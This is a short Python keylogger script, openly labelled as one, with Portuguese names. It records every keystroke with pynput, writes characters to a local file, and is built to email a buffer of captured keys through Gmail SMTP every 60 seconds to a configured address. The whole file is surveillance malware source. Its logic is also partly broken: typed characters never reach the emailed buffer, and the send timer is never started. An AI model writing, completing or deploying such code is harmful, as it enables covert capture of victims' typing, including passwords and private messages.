import smtplib
from email.mime.text import MIMEText
from threading import Timer

from pynput import keyboard

EMAIL_ORIGEM = ""
EMAIL_DESTINO = ""
SENHA_EMAIL = ""
LOG = ""


IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.shift_l,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.alt,
    keyboard.Key.alt_r,
    keyboard.Key.alt_l,
    keyboard.Key.cmd,
    keyboard.Key.cmd_r,
    keyboard.Key.cmd_l,
    keyboard.Key.caps_lock,
}


def enviar_email():
    global LOG

    if LOG:
        msg = MIMEText(LOG)
        msg["SUBJECT"] = "Keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.sendmail(EMAIL_ORIGEM, EMAIL_DESTINO, msg.as_string())
        except smtplib.SMTPException as e:
            print(f"Erro ao enviar email: {e}")

    LOG = ""

    Timer(60, enviar_email).start()


def on_press(key):
    global LOG

    if key in IGNORAR:
        return

    try:
        print(key)

        with open("keylogger.txt", "a", encoding="utf-8") as file:
            file.write(key.char)

    except AttributeError:
        with open("keylogger.txt", "a", encoding="utf-8") as file:
            match key:
                case keyboard.Key.space:
                    LOG += " "
                case keyboard.Key.enter:
                    LOG += "\n"
                case keyboard.Key.backspace:
                    LOG += "[BACKSPACE]"
                case keyboard.Key.tab:
                    LOG += "\t"
                case keyboard.Key.esc:
                    LOG += "[ESC]"
                case _:
                    LOG += f"[{key}] "


with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
